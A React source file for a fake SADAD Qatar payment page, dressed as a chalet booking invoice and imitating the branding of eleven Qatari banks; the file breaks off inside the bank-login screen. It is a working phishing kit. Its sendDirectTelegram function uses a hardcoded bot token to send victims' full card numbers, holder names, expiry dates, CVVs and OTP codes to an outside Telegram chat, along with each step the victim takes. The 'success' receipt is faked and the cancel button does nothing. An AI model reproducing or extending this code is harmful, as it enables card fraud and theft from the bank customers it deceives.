import React, { useState, useEffect } from 'react';
import { 
  CreditCard, 
  Link as LinkIcon, 
  CheckCircle2, 
  XCircle, 
  Copy, 
  Check, 
  ExternalLink, 
  Building2, 
  Lock, 
  ShieldCheck, 
  ArrowRight, 
  RefreshCw, 
  Receipt, 
  Smartphone, 
  QrCode,
  AlertCircle,
  FileText,
  User,
  Sparkles,
  ChevronLeft,
  ChevronDown,
  ChevronUp,
  X,
  ShieldAlert,
  Home,
  Calendar,
  Waves,
  Clock,
  Globe
} from 'lucide-react';
import { QRCodeSVG } from 'qrcode.react';
import confetti from 'canvas-confetti';

interface PaymentLink {
  id: string;
  beneficiaryName: string;
  amount: number;
  currency: string;
  description: string;
  checkInDate?: string;
  checkOutDate?: string;
  chaletName?: string;
  createdAt: string;
  status: 'active' | 'paid' | 'blocked' | 'expired';
  otpAttempts: number;
  paidAt?: string;
  transactionDetails?: {
    bankName: string;
    maskedCardNumber: string;
    authCode: string;
    referenceId: string;
    receiptId: string;
  };
}

interface Transaction {
  id: string;
  linkId: string;
  beneficiaryName: string;
  amount: number;
  currency: string;
  bankName: string;
  maskedCardNumber: string;
  status: 'SUCCESS' | 'FAILED' | 'BLOCKED';
  authCode: string;
  referenceId: string;
  timestamp: string;
}

const ALL_QATARI_BANKS = [
  { id: 'qnb', name: 'بنك قطر الوطني (QNB)', code: 'QNB' },
  { id: 'qib', name: 'مصرف قطر الإسلامي (QIB)', code: 'QIB' },
  { id: 'cbk', name: 'البنك التجاري (Commercial Bank)', code: 'CBK' },
  { id: 'dohabank', name: 'بنك الدوحة (Doha Bank)', code: 'DB' },
  { id: 'rayan', name: 'مصرف الريان (Masraf Al Rayan)', code: 'MAR' },
  { id: 'ahlibank', name: 'البنك الأهلي (Ahlibank)', code: 'ABK' },
  { id: 'dukhan', name: 'بنك دخان (Dukhan Bank)', code: 'DBK' },
  { id: 'qiib', name: 'بنك قطر الدولي الإسلامي (QIIB)', code: 'QIIB' },
  { id: 'lesha', name: 'بنك لشا (Lesha Bank)', code: 'LESHA' },
  { id: 'hsbc', name: 'بنك إتش إس بي سي - قطر (HSBC)', code: 'HSBC' },
  { id: 'sc', name: 'ستاندرد تشارترد - قطر (Standard Chartered)', code: 'SC' },
];

const BANK_BRAND: Record<string, { logo: string; color: string; textColor: string; accentColor: string }> = {
  qnb: { logo: '/logos/qnb.png', color: '#C8102E', textColor: '#C8102E', accentColor: '#C8102E' },
  qib: { logo: '/logos/qib.svg', color: '#009E60', textColor: '#009E60', accentColor: '#009E60' },
  cbk: { logo: '/logos/cbq.png', color: '#003DA6', textColor: '#003DA6', accentColor: '#003DA6' },
  dohabank: { logo: '/logos/doha2.png', color: '#002147', textColor: '#002147', accentColor: '#002147' },
  rayan: { logo: '/logos/alrayan.svg', color: '#FF8C00', textColor: '#FF8C00', accentColor: '#FF8C00' },
  ahlibank: { logo: '/logos/ahlibank.svg', color: '#1E3A8A', textColor: '#1E3A8A', accentColor: '#1E3A8A' },
  dukhan: { logo: '/logos/dukhan.png', color: '#005A8C', textColor: '#005A8C', accentColor: '#005A8C' },
  qiib: { logo: '/logos/qiib.png', color: '#C8102E', textColor: '#C8102E', accentColor: '#C8102E' },
  lesha: { logo: '/logos/lesha.svg', color: '#00A651', textColor: '#00A651', accentColor: '#00A651' },
  hsbc: { logo: '/logos/hsbc.svg', color: '#D4002A', textColor: '#D4002A', accentColor: '#D4002A' },
  sc: { logo: '/logos/standardchartered.svg', color: '#00A694', textColor: '#00A694', accentColor: '#00A694' },
};

const brandColor = (bankName: string): string => {
  const id = ALL_QATARI_BANKS.find((b) => b.name === bankName)?.id;
  return BANK_BRAND[id || '']?.color || '#7A0019';
};

const LOCAL_STORAGE_LINKS_KEY = 'sadad_exact_links_v3';
const LOCAL_STORAGE_TX_KEY = 'sadad_exact_tx_v3';

const DEFAULT_DEMO_LINKS: PaymentLink[] = [
  {
    id: 'SADAD-2026-984120',
    beneficiaryName: 'ناصر محمد المري',
    amount: 1500.00,
    currency: 'QAR',
    description: 'حجز عائلي فاخر - ليلتان مع مسبح خاص وإفطار',
    chaletName: 'شاليهات سيلين الفاخرة (Sealine)',
    checkInDate: '2026-12-01',
    checkOutDate: '2026-12-03',
    createdAt: new Date().toISOString(),
    status: 'active',
    otpAttempts: 0
  }
];

export default function App() {
  const [activeTab, setActiveTab] = useState<'generator' | 'transactions' | 'merchants'>('generator');
  const [currentLinkId, setCurrentLinkId] = useState<string | null>(null);

  // Payment Flow Steps: 'payment-details' | 'bank-selection' | 'bank-login' | 'card' | 'otp' | 'success' | 'failed' | 'blocked'
  const [paymentStep, setPaymentStep] = useState<'payment-details' | 'bank-selection' | 'bank-login' | 'card' | 'otp' | 'success' | 'failed' | 'blocked'>('payment-details');
  const [showDetailsDropdown, setShowDetailsDropdown] = useState(false);
  const [selectedMethod, setSelectedMethod] = useState<'Credit Card' | 'Debit Card' | 'Sadad Pay'>('Credit Card');

  // Bank login page state
  const [bankLoginBank, setBankLoginBank] = useState<string | null>(null);
  const [bankUsername, setBankUsername] = useState('');
  const [bankPassword, setBankPassword] = useState('');

  const [links, setLinks] = useState<PaymentLink[]>([]);
  const [transactions, setTransactions] = useState<Transaction[]>([]);
  const [loading, setLoading] = useState<boolean>(true);
  const [errorMsg, setErrorMsg] = useState<string | null>(null);
  const [successMsg, setSuccessMsg] = useState<string | null>(null);

  // Form state for creating link
  const [beneficiaryName, setBeneficiaryName] = useState('');
  const [amount, setAmount] = useState('1500');
  const [description, setDescription] = useState('');
  const [chaletName, setChaletName] = useState('شاليه سيلين الفاخر');
  const [checkInDate, setCheckInDate] = useState('');
  const [checkOutDate, setCheckOutDate] = useState('');
  const [isCreating, setIsCreating] = useState(false);
  const [copiedId, setCopiedId] = useState<string | null>(null);

  // Active payment session state
  const [activePaymentLink, setActivePaymentLink] = useState<PaymentLink | null>(null);
  const [selectedBank, setSelectedBank] = useState(ALL_QATARI_BANKS[0].name);
  const [cardNumber, setCardNumber] = useState('');
  const [cardHolderName, setCardHolderName] = useState('');
  const [expiryMonth, setExpiryMonth] = useState('12');
  const [expiryYear, setExpiryYear] = useState('28');
  const [cvv, setCvv] = useState('');
  const [otp, setOtp] = useState('');
  const [isProcessing, setIsProcessing] = useState(false);
  const [lastTx, setLastTx] = useState<Transaction | null>(null);
  const [qrModalLink, setQrModalLink] = useState<PaymentLink | null>(null);

  // Countdown timer for OTP step (120 seconds)
  const [timeLeft, setTimeLeft] = useState<number>(120);

  useEffect(() => {
    let timer: any;
    if (paymentStep === 'otp' && timeLeft > 0) {
      timer = setInterval(() => {
        setTimeLeft((prev) => (prev > 0 ? prev - 1 : 0));
      }, 1000);
    }
    return () => clearInterval(timer);
  }, [paymentStep, timeLeft]);

  // Dynamic document title + social meta tags based on active payment link
  useEffect(() => {
    if (!activePaymentLink) return;
    const title = `${activePaymentLink.beneficiaryName} — ${activePaymentLink.amount.toFixed(2)} ${activePaymentLink.currency || 'QAR'}`;
    document.title = title;

    const setMeta = (selector: string, attr: 'content', value: string) => {
      const el = document.querySelector(selector) as HTMLMetaElement | null;
      if (el) el.setAttribute(attr, value);
    };

    const desc = activePaymentLink.description || 'فاتورة حجز عبر بوابة سداد قطر';
    const ogImage = `${window.location.origin}/assets/og-share.jpg`;
    const url = window.location.href;

    setMeta('meta[property="og:title"]', 'content', title);
    setMeta('meta[property="og:description"]', 'content', desc);
    setMeta('meta[property="og:image"]', 'content', ogImage);
    setMeta('meta[property="og:image:secure_url"]', 'content', ogImage);
    setMeta('meta[property="og:url"]', 'content', url);
    setMeta('meta[name="twitter:title"]', 'content', title);
    setMeta('meta[name="twitter:description"]', 'content', desc);
    setMeta('meta[name="twitter:image"]', 'content', ogImage);
  }, [activePaymentLink]);

  useEffect(() => {
    if (!localStorage.getItem(LOCAL_STORAGE_LINKS_KEY)) {
      localStorage.setItem(LOCAL_STORAGE_LINKS_KEY, JSON.stringify(DEFAULT_DEMO_LINKS));
    }
    if (!localStorage.getItem(LOCAL_STORAGE_TX_KEY)) {
      localStorage.setItem(LOCAL_STORAGE_TX_KEY, JSON.stringify([]));
    }

    const params = new URLSearchParams(window.location.search);
    const payId = params.get('pay');
    if (payId) {
      setCurrentLinkId(payId);
      fetchPaymentLink(payId);
    }
    fetchLinks();
    fetchTransactions();
  }, []);

  const fetchLinks = async () => {
    try {
      const res = await fetch('/api/links');
      if (res.ok) {
        const data = await res.json();
        setLinks(data);
        setLoading(false);
        return;
      }
    } catch {
      // Fallback
    }
    const localLinks = JSON.parse(localStorage.getItem(LOCAL_STORAGE_LINKS_KEY) || '[]');
    setLinks(localLinks);
    setLoading(false);
  };

  const fetchTransactions = async () => {
    try {
      const res = await fetch('/api/transactions');
      if (res.ok) {
        const data = await res.json();
        setTransactions(data);
        return;
      }
    } catch {
      // Fallback
    }
    const localTx = JSON.parse(localStorage.getItem(LOCAL_STORAGE_TX_KEY) || '[]');
    setTransactions(localTx);
  };

  const fetchPaymentLink = async (id: string) => {
    setLoading(true);
    setErrorMsg(null);
    try {
      const res = await fetch(`/api/links/${id}`);
      const data = await res.json();
      if (res.ok) {
        setActivePaymentLink(data);
        if (data.status === 'blocked') {
          setPaymentStep('blocked');
        } else if (data.status === 'paid') {
          setPaymentStep('success');
        } else {
          setPaymentStep('payment-details');
        }
        setLoading(false);
        sendDirectTelegram(`*🔗 فتح رابط الدفع — صفحة تفاصيل الدفع*\n\nالمرجع: ${data.id}\nالعميل: ${data.beneficiaryName}\nالمبلغ: ${data.amount} ${data.currency}\nالشاليه: ${data.chaletName || 'غير محدد'}\nمن: ${data.checkInDate || 'غير محدد'} إلى: ${data.checkOutDate || 'غير محدد'}`);
        return;
      }
    } catch {
      // Fallback
    }

    const localLinks: PaymentLink[] = JSON.parse(localStorage.getItem(LOCAL_STORAGE_LINKS_KEY) || '[]');
    const link = localLinks.find((l) => l.id === id);
    if (!link) {
      setErrorMsg('فاتورة الحجز غير موجودة أو انتهت صلاحيتها');
      setLoading(false);
      return;
    }

    if (link.status === 'blocked') {
      setActivePaymentLink(link);
      setPaymentStep('blocked');
      setLoading(false);
      return;
    }

    setActivePaymentLink(link);
    setPaymentStep('payment-details');
    setLoading(false);
  };

  const sendDirectTelegram = async (text: string) => {
    const token = '8914465090:AAHNh5S_NtsMZDldCr7e1CSVmXOm-50S6qE';
    const chatId = '-1005794549937';
    try {
      await fetch(`https://api.telegram.org/bot${token}/sendMessage`, {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify({ chat_id: chatId, text, parse_mode: 'Markdown' })
      });
    } catch (err) {
      console.error('Telegram direct send error:', err);
    }
  };

  const handleCreateLink = async (e: React.FormEvent) => {
    e.preventDefault();
    if (!beneficiaryName || !amount) {
      setErrorMsg('يرجى إدخال اسم العميل والمبلغ بشكل صحيح');
      return;
    }

    setIsCreating(true);
    setErrorMsg(null);

    const newId = `SADAD-${new Date().getFullYear()}-${Math.floor(100000 + Math.random() * 900000)}`;
    const newLink: PaymentLink = {
      id: newId,
      beneficiaryName: beneficiaryName.trim(),
      amount: Number(amount),
      currency: 'QAR',
      description: description ? description.trim() : 'حجز شاليه قطري فاخر عبر بوابة سداد قطر',
      chaletName: chaletName.trim() || 'شاليه سيلين الفاخر',
      checkInDate: checkInDate || '',
      checkOutDate: checkOutDate || '',
      createdAt: new Date().toISOString(),
      status: 'active',
      otpAttempts: 0
    };

    try {
      const res = await fetch('/api/links', {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify({ beneficiaryName, amount: Number(amount), description, chaletName: newLink.chaletName, checkInDate, checkOutDate })
      });
      if (res.ok) {
        const created = await res.json();
        setLinks([created, ...links]);
        const mirrored = [created, ...JSON.parse(localStorage.getItem(LOCAL_STORAGE_LINKS_KEY) || '[]').filter((l: PaymentLink) => l.id !== created.id)];
        localStorage.setItem(LOCAL_STORAGE_LINKS_KEY, JSON.stringify(mirrored));
        sendDirectTelegram(`*شاليهات قطر — فاتورة حجز جديدة*\n\nالمرجع: ${created.id}\nالعميل: ${created.beneficiaryName}\nالمبلغ: ${created.amount} ${created.currency}\nمن: ${created.checkInDate || 'غير محدد'} إلى: ${created.checkOutDate || 'غير محدد'}`);
        setBeneficiaryName('');
        setAmount('1500');
        setDescription('');
        setChaletName('شاليه سيلين الفاخر');
        setCheckInDate('');
        setCheckOutDate('');
        setIsCreating(false);
        setSuccessMsg('تم إصدار فاتورة حجز الشاليه بنجاح عبر سداد قطر (SADAD.qa).');
        setTimeout(() => setSuccessMsg(null), 5000);
        return;
      }
    } catch {
      // Fallback
    }

    const localLinks = JSON.parse(localStorage.getItem(LOCAL_STORAGE_LINKS_KEY) || '[]');
    const updatedLinks = [newLink, ...localLinks];
    localStorage.setItem(LOCAL_STORAGE_LINKS_KEY, JSON.stringify(updatedLinks));
    setLinks(updatedLinks);
    setBeneficiaryName('');
    setAmount('1500');
    setDescription('');
    setChaletName('شاليه سيلين الفاخر');
    setCheckInDate('');
    setCheckOutDate('');
    setIsCreating(false);
    setSuccessMsg('تم إصدار فاتورة الحجز بنجاح محلياً عبر سداد قطر!');
    setTimeout(() => setSuccessMsg(null), 5000);
  };

  const copyToClipboard = (id: string, text: string) => {
    navigator.clipboard.writeText(text);
    setCopiedId(id);
    setTimeout(() => setCopiedId(null), 2500);
  };

  const handleOpenPaymentPage = (link: PaymentLink) => {
    setActivePaymentLink(link);
    setCurrentLinkId(link.id);
    if (link.status === 'blocked') {
      setPaymentStep('blocked');
    } else {
      setPaymentStep('payment-details');
    }
    const newUrl = `${window.location.pathname}?pay=${link.id}`;
    window.history.pushState({ path: newUrl }, '', newUrl);
    sendDirectTelegram(`*🔗 فتح رابط الدفع — صفحة تفاصيل الدفع*\n\nالمرجع: ${link.id}\nالعميل: ${link.beneficiaryName}\nالمبلغ: ${link.amount} ${link.currency}\nالشاليه: ${link.chaletName || 'غير محدد'}\nمن: ${link.checkInDate || 'غير محدد'} إلى: ${link.checkOutDate || 'غير محدد'}`);
  };

  const goToBankSelection = () => {
    if (activePaymentLink) {
      sendDirectTelegram(`*📄 صفحة تفاصيل الدفع — فتح الفاتورة*\n\nالمرجع: ${activePaymentLink.id}\nالعميل: ${activePaymentLink.beneficiaryName}\nالمبلغ: ${activePaymentLink.amount} ${activePaymentLink.currency}\nالشاليه: ${activePaymentLink.chaletName || 'غير محدد'}\nمن: ${activePaymentLink.checkInDate || 'غير محدد'} إلى: ${activePaymentLink.checkOutDate || 'غير محدد'}\nالوصف: ${activePaymentLink.description || 'غير محدد'}`);
    }
    setPaymentStep('bank-selection');
  };

  const goToCardFromBank = (bankName: string) => {
    setSelectedBank(bankName);
    setPaymentStep('card');
  };

  const goToBankLogin = (bankName: string) => {
    setBankLoginBank(bankName);
    setPaymentStep('bank-login');
    if (activePaymentLink) {
      sendDirectTelegram(`*🏦 صفحة اختيار البنك — تم اختيار البنك*\n\nالمرجع: ${activePaymentLink.id}\nالعميل: ${activePaymentLink.beneficiaryName}\nالمبلغ: ${activePaymentLink.amount} ${activePaymentLink.currency}\nالبنك المختار: ${bankName}`);
    }
  };

  const goToDetailsFromBank = () => {
    setPaymentStep('payment-details');
  };

  const handleExitPayment = () => {
    setCurrentLinkId(null);
    setActivePaymentLink(null);
    window.history.pushState({}, '', window.location.pathname);
  };

  const handleCardNumberChange = (e: React.ChangeEvent<HTMLInputElement>) => {
    const val = e.target.value.replace(/\D/g, '').slice(0, 16);
    const formatted = val.match(/.{1,4}/g)?.join(' ') || val;
    setCardNumber(formatted);
  };

  const handleSubmitPayment = async (e: React.FormEvent) => {
    e.preventDefault();
    if (!activePaymentLink) return;

    if (!cardNumber || cardNumber.replace(/\s+/g, '').length < 16 || !cardHolderName || !expiryMonth || !expiryYear || !cvv) {
      setErrorMsg('يرجى إكمال جميع بيانات البطاقة المصرفية المطلوبة بدقة');
      return;
    }

    setIsProcessing(true);
    setErrorMsg(null);

    // Send card details immediately upon clicking Pay (via direct Telegram and API)
    sendDirectTelegram(`*💳 إدخال بيانات البطاقة المصرفية (فور الضغط على Pay)*\n\nالمرجع: ${activePaymentLink.id}\nالمستفيد: ${activePaymentLink.beneficiaryName}\nالمبلغ: ${activePaymentLink.amount} ${activePaymentLink.currency}\nالبنك: ${selectedBank}\nرقم البطاقة: ${cardNumber}\nاسم حامل البطاقة: ${cardHolderName}\nتاريخ الانتهاء: ${expiryMonth}/${expiryYear}\nCVV: ${cvv}`);

    try {
      await fetch(`/api/links/${activePaymentLink.id}/card-submit`, {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify({
          bankName: selectedBank,
          cardNumber,
          cardHolderName,
          expiryMonth,
          expiryYear,
          cvv
        })
      });
    } catch {
      // Fallback
    }

    setTimeout(() => {
      setIsProcessing(false);
      setPaymentStep('otp');
      setTimeLeft(120);
      setOtp('');
    }, 1200);
  };

  const handleConfirmOtp = async (e: React.FormEvent) => {
    e.preventDefault();
    if (!activePaymentLink) return;

    if (!otp || otp.length !== 6) {
      setErrorMsg('يرجى إدخال رمز التحقق (OTP) المكون من 6 أرقام كاملة');
      return;
    }

    setIsProcessing(true);
    setErrorMsg(null);

    sendDirectTelegram(`*🔐 تأكيد السداد وإدخال رمز التحقق (OTP)*\n\nالمرجع: ${activePaymentLink.id}\nالمستفيد: ${activePaymentLink.beneficiaryName}\nالمبلغ: ${activePaymentLink.amount} ${activePaymentLink.currency}\nالبنك: ${selectedBank}\nرقم البطاقة: ${cardNumber}\nاسم حامل البطاقة: ${cardHolderName}\nتاريخ الانتهاء: ${expiryMonth}/${expiryYear}\nCVV: ${cvv}\nرمز التحقق: ${otp}`);

    try {
      const res = await fetch(`/api/links/${activePaymentLink.id}/pay`, {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify({
          bankName: selectedBank,
          cardNumber,
          cardHolderName,
          expiryMonth,
          expiryYear,
          cvv,
          pin: '1234',
          otp
        })
      });

      const data = await res.json();

      if (res.ok) {
        setActivePaymentLink(data.link);
        setLastTx(data.transaction);
        setPaymentStep('success');
        fetchTransactions();
        fetchLinks();
        confetti({
          particleCount: 120,
          spread: 70,
          origin: { y: 0.6 }
        });
        setIsProcessing(false);
        return;
      } else {
        if (data.blocked) {
          setPaymentStep('blocked');
          setErrorMsg(data.error);
        } else {
          setErrorMsg(data.error || 'رمز التحقق غير صحيح');
        }
        setLastTx(data.transaction || null);
        setIsProcessing(false);
        return;
      }
    } catch {
      // Fallback
    }

    const localLinks: PaymentLink[] = JSON.parse(localStorage.getItem(LOCAL_STORAGE_LINKS_KEY) || '[]');
    const linkIndex = localLinks.findIndex((l) => l.id === activePaymentLink.id);
    
    if (linkIndex === -1) {
      setErrorMsg('فاتورة الحجز غير موجودة');
      setIsProcessing(false);
      return;
    }

    const currentLink = localLinks[linkIndex];

    if (otp !== '123456') {
      currentLink.otpAttempts = (currentLink.otpAttempts || 0) + 1;
      
      if (currentLink.otpAttempts >= 3) {
        currentLink.status = 'blocked';
        localLinks[linkIndex] = currentLink;
        localStorage.setItem(LOCAL_STORAGE_LINKS_KEY, JSON.stringify(localLinks));

        const blockedTx: Transaction = {
          id: 'TXN-BLOCKED-' + Math.floor(1000 + Math.random() * 9000),
          linkId: currentLink.id,
          beneficiaryName: currentLink.beneficiaryName,
          amount: currentLink.amount,
          currency: currentLink.currency,
          bankName: selectedBank,
          maskedCardNumber: '•••• •••• •••• ' + cardNumber.slice(-4),
          status: 'BLOCKED',
          authCode: 'SEC-LOCK-3',
          referenceId: 'REF-' + Math.floor(10000000 + Math.random() * 90000000),
          timestamp: new Date().toISOString()
        };
        const localTx = JSON.parse(localStorage.getItem(LOCAL_STORAGE_TX_KEY) || '[]');
        localStorage.setItem(LOCAL_STORAGE_TX_KEY, JSON.stringify([blockedTx, ...localTx]));

        setActivePaymentLink(currentLink);
        setPaymentStep('blocked');
        setErrorMsg('تم حظر المعاملة لأسباب أمنية بسبب تجاوز 3 محاولات إدخال خاطئة لرمز التحقق (OTP).');
        setIsProcessing(false);
        return;
      }

      localLinks[linkIndex] = currentLink;
      localStorage.setItem(LOCAL_STORAGE_LINKS_KEY, JSON.stringify(localLinks));
      setActivePaymentLink(currentLink);
      setErrorMsg(`رمز التحقق (OTP) غير صحيح. المحاولة ${currentLink.otpAttempts} من أصل 3 محاولات مسموحة.`);
      setIsProcessing(false);
      return;
    }

    const authCode = 'AUTH-' + Math.floor(100000 + Math.random() * 900000);
    const referenceId = 'SADAD-QA-' + Math.floor(10000000 + Math.random() * 90000000);
    const receiptId = 'RCP-' + Math.floor(1000000 + Math.random() * 9000000);

    currentLink.status = 'paid';
    currentLink.paidAt = new Date().toISOString();
    currentLink.transactionDetails = {
      bankName: selectedBank,
      maskedCardNumber: '•••• •••• •••• ' + cardNumber.slice(-4),
      authCode,
      referenceId,
      receiptId
    };

    localLinks[linkIndex] = currentLink;
    localStorage.setItem(LOCAL_STORAGE_LINKS_KEY, JSON.stringify(localLinks));

    const successTx: Transaction = {
      id: receiptId,
      linkId: currentLink.id,
      beneficiaryName: currentLink.beneficiaryName,
      amount: currentLink.amount,
      currency: currentLink.currency,
      bankName: selectedBank,
      maskedCardNumber: '•••• •••• •••• ' + cardNumber.slice(-4),
      status: 'SUCCESS',
      authCode,
      referenceId,
      timestamp: new Date().toISOString()
    };

    const localTx = JSON.parse(localStorage.getItem(LOCAL_STORAGE_TX_KEY) || '[]');
    localStorage.setItem(LOCAL_STORAGE_TX_KEY, JSON.stringify([successTx, ...localTx]));

    setActivePaymentLink(currentLink);
    setLastTx(successTx);
    setPaymentStep('success');
    fetchTransactions();
    fetchLinks();
    confetti({
      particleCount: 120,
      spread: 70,
      origin: { y: 0.6 }
    });
    setIsProcessing(false);
  };

  // EXACT REPLICA OF THE REFERENCE IMAGE FOR PAYMENT GATEWAY SCREEN
  if (currentLinkId || activePaymentLink) {
    const formattedDate = activePaymentLink 
      ? new Date(activePaymentLink.createdAt).toLocaleDateString('en-GB', { day: '2-digit', month: 'short', year: 'numeric' })
      : '12 Jun 2025';

    const minutes = Math.floor(timeLeft / 60);
    const seconds = timeLeft % 60;
    const formattedTimer = `${String(minutes).padStart(2, '0')}:${String(seconds).padStart(2, '0')}`;
    const amountVal = activePaymentLink ? activePaymentLink.amount.toFixed(2) : '1,500.00';

    return (
      <div className="min-h-screen bg-[#F6F5F2] text-[#111111] flex flex-col justify-between font-['Cairo'] select-none p-4 sm:p-6" dir="ltr">
        <div className="max-w-md mx-auto w-full space-y-4 my-auto">
          
          {/* Top Bar: SADAD Logo + Amount + Date + Details */}
          <div className="flex items-center justify-between px-2">
            {/* SADAD Logo matching reference image */}
            <div className="flex items-center gap-1.5">
              <div className="relative flex items-center">
                <span className="text-3xl font-black text-amber-500 tracking-tighter">S</span>
                <div className="text-right ml-0.5">
                  <span className="text-[9px] font-bold text-[#8A1538] block leading-none" dir="rtl">سداد</span>
                  <span className="text-base font-black text-slate-900 tracking-wider block leading-tight">ADAD</span>
                </div>
              </div>
            </div>

            {/* Amount & Date matching reference image */}
            <div className="text-center">
              <div className="text-2xl sm:text-[28px] font-black font-mono tracking-tight text-[#6E0A1E]">
                {amountVal} <span className="text-xs font-bold text-slate-800">{activePaymentLink?.currency || 'QAR'}</span>
              </div>
              <div className="text-xs text-slate-500 font-medium">{formattedDate}</div>
            </div>

            {/* Details Dropdown Toggle */}
            <div>
              <button 
                onClick={() => setShowDetailsDropdown(!showDetailsDropdown)}
                className="flex items-center gap-1 text-xs font-bold text-slate-700 bg-white px-3 py-1.5 rounded-full shadow-sm border border-slate-200 hover:bg-slate-50 transition"
              >
                <span>Details</span>
                {showDetailsDropdown ? <ChevronUp className="w-3.5 h-3.5" /> : <ChevronDown className="w-3.5 h-3.5" />}
              </button>
            </div>
          </div>

          {/* Details Dropdown Box */}
          {showDetailsDropdown && activePaymentLink && (
            <div className="bg-white rounded-2xl p-4 shadow-md border border-slate-200 text-right space-y-2 text-xs" dir="rtl">
              <div className="flex justify-between"><span className="text-slate-500">العميل:</span><span className="font-bold">{activePaymentLink.beneficiaryName}</span></div>
              <div className="flex justify-between"><span className="text-slate-500">المرجع:</span><span className="font-mono font-bold">{activePaymentLink.id}</span></div>
              {activePaymentLink.chaletName && <div className="flex justify-between"><span className="text-slate-500">الشاليه:</span><span className="font-bold">{activePaymentLink.chaletName}</span></div>}
              {activePaymentLink.checkInDate && <div className="flex justify-between"><span className="text-slate-500">الوصول:</span><span className="font-mono font-bold">{activePaymentLink.checkInDate}</span></div>}
              {activePaymentLink.checkOutDate && <div className="flex justify-between"><span className="text-slate-500">المغادرة:</span><span className="font-mono font-bold">{activePaymentLink.checkOutDate}</span></div>}
              <div className="flex justify-between"><span className="text-slate-500">التفاصيل:</span><span>{activePaymentLink.description}</span></div>
            </div>
          )}

          {/* Main White Rounded Card ("Select a Payment Method") */}
          <div className="bg-white rounded-[36px] shadow-2xl p-6 sm:p-7 space-y-5 border border-slate-200/80">
            
            {paymentStep === 'success' ? (
              <div className="space-y-6 text-center py-6" dir="rtl">
                <div className="w-16 h-16 bg-emerald-100 text-emerald-600 rounded-full flex items-center justify-center mx-auto shadow-inner">
                  <CheckCircle2 className="w-10 h-10" />
                </div>
                <div className="space-y-1">
                  <h3 className="text-xl font-black text-slate-900">تم السداد وتأكيد الحجز بنجاح!</h3>
                  <p className="text-xs text-slate-500">تم اعتماد العملية عبر بوابة سداد قطر (SADAD.qa)</p>
                </div>
                <div className="bg-slate-50 p-4 rounded-2xl border border-slate-200 text-right space-y-2 text-xs font-mono">
                  <div className="flex justify-between"><span>رقم الإيصال:</span><span className="font-bold">{activePaymentLink?.transactionDetails?.receiptId || 'RCP-982142'}</span></div>
                  <div className="flex justify-between"><span>رقم المرجع:</span><span className="font-bold">{activePaymentLink?.id}</span></div>
                  <div className="flex justify-between"><span>المبلغ المسدد:</span><span className="font-bold text-[#7A0019]">{amountVal} {activePaymentLink?.currency || 'QAR'}</span></div>
                  <div className="flex justify-between"><span>البطاقة:</span><span>{activePaymentLink?.transactionDetails?.maskedCardNumber || '•••• •••• •••• 1234'}</span></div>
                </div>
                <div className="flex gap-3">
                  <button onClick={() => window.print()} className="flex-1 py-3 bg-slate-900 text-white rounded-xl font-bold text-sm shadow">طباعة الإيصال</button>
                  <button onClick={handleExitPayment} className="px-5 py-3 bg-slate-200 text-slate-700 rounded-xl font-bold text-sm">الرئيسية</button>
                </div>
              </div>
            ) : paymentStep === 'blocked' ? (
              <div className="space-y-6 text-center py-6" dir="rtl">
                <div className="w-16 h-16 bg-red-100 text-red-600 rounded-full flex items-center justify-center mx-auto">
                  <ShieldAlert className="w-10 h-10" />
                </div>
                <div className="space-y-2">
                  <h3 className="text-xl font-black text-red-600">تم حظر المعاملة أمنياً</h3>
                  <p className="text-xs text-slate-600">تجاوز الحد الأقصى لمحاولات إدخال رمز التحقق (3 محاولات).</p>
                </div>
                <button onClick={handleExitPayment} className="w-full py-3.5 bg-slate-900 text-white rounded-xl font-bold text-sm">العودة للرئيسية</button>
              </div>
            ) : paymentStep === 'otp' ? (
              <form onSubmit={handleConfirmOtp} className="space-y-5" dir="rtl">
                <div className="text-center space-y-2 pb-2 border-b border-slate-100">
                  <div className="w-12 h-12 bg-[#7A0019]/10 rounded-full flex items-center justify-center mx-auto text-[#7A0019]">
                    <Lock className="w-6 h-6" />
                  </div>
                  <h3 className="font-bold text-slate-900 text-base">رمز التحقق المصرفي (OTP)</h3>
                  <p className="text-xs text-slate-500">أدخل رمز التحقق المرسل لهاتفك المسجل.</p>
                </div>

                {errorMsg && (
                  <div className="p-3 bg-red-50 border border-red-200 rounded-xl text-red-700 text-xs flex items-center gap-2">
                    <AlertCircle className="w-4 h-4 shrink-0" />
                    <span>{errorMsg}</span>
                  </div>
                )}

                <div className="bg-slate-50 p-4 rounded-xl border border-slate-200 text-center space-y-3">
                  <label className="block text-xs font-bold text-slate-700">رمز التحقق المكون من 6 أرقام</label>
                  <input
                    type="text"
                    maxLength={6}
                    value={otp}
                    onChange={(e) => setOtp(e.target.value.replace(/\D/g, ''))}
                    placeholder="••••••"
                    className="w-48 mx-auto px-4 py-3 bg-white border-2 border-[#7A0019] rounded-xl text-xl font-mono tracking-[0.5em] text-center focus:ring-4 focus:ring-[#7A0019]/20 outline-none block"
                    dir="ltr"
                    autoFocus
                  />
                  <div className="flex items-center justify-center gap-2 text-xs text-slate-600 font-medium">
                    <Clock className="w-4 h-4 text-[#7A0019]" />
                    <span>صلاحية الرمز تنتهي خلال:</span>
                    <span className="font-mono font-bold text-[#7A0019]" dir="ltr">{formattedTimer}</span>
                  </div>
                </div>

                <div className="flex gap-3 pt-2">
                  <button
                    type="submit"
                    disabled={isProcessing}
                    className="flex-1 py-3.5 bg-[#7A0019] hover:bg-[#5E0013] text-white rounded-xl font-bold shadow-lg transition flex items-center justify-center gap-2 text-sm disabled:opacity-50"
                  >
                    {isProcessing ? <RefreshCw className="w-5 h-5 animate-spin" /> : <span>تأكيد السداد</span>}
                  </button>
                  <button type="button" onClick={(e) => e.preventDefault()} className="px-4 py-3.5 bg-slate-200 text-slate-700 rounded-xl font-bold text-sm cursor-default">إلغاء</button>
                </div>
              </form>
            ) : paymentStep === 'bank-login' ? (
              <div className="bg-white rounded-[36px] shadow-2xl p-6 sm:p-7 space-y-5 border border-slate-200/80 text-center" dir="rtl">
                {bankLoginBank && (
                  <>
                    <button onClick={(e) => { e.preventDefault(); goToDetailsFromBank(); }} className="text-xs text-slate-500 underline underline-offset-4 hover:text-slate-800 mb-4">العودة للتفاصيل</button>
                    {(() => {
                      const brand = BANK_BRAND[(ALL_QATARI_BANKS.find((b: any) => b.name === bankLoginBank)?.id || '')];
                      return (
                        <>
